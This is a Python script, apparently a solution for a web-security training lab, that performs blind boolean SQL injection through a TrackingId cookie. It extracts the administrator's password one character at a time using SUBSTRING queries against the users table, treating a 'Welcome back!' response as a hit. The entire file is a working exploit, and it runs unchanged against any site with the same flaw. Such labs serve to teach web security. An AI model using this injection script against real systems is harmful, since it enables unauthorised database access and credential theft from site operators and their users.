
import requests
import string
import time

# Lab configuration
URL = "https://YOUR-LAB-ID.web-security-academy.net/"
TRACKING_ID = "YOUR_TRACKING_ID"
SESSION = "YOUR_SESSION_COOKIE"

PASSWORD_LENGTH = 20
CHARACTERS = string.ascii_lowercase + string.digits

password = ""

for position in range(1, PASSWORD_LENGTH + 1):

    found = False

    for char in CHARACTERS:

        payload = (
            f"{TRACKING_ID}' AND "
            f"(SELECT SUBSTRING(password,{position},1) "
            f"FROM users WHERE username='administrator')='{char}"
        )

        cookies = {
            "TrackingId": payload,
            "session": SESSION
        }

        try:
            response = requests.get(
                URL,
                cookies=cookies,
                timeout=10
            )

            if "Welcome back!" in response.text:
                password += char

                print(f"[+] Position {position}: {char}")
                print(f"[+] Password so far: {password}")

                found = True
                break

            time.sleep(0.05)

        except requests.RequestException as error:
            print(f"[-] Request failed: {error}")
            break

    if not found:
        print(f"[-] No character found at position {position}")
        break

print("\n[*] Extracted password:", password)
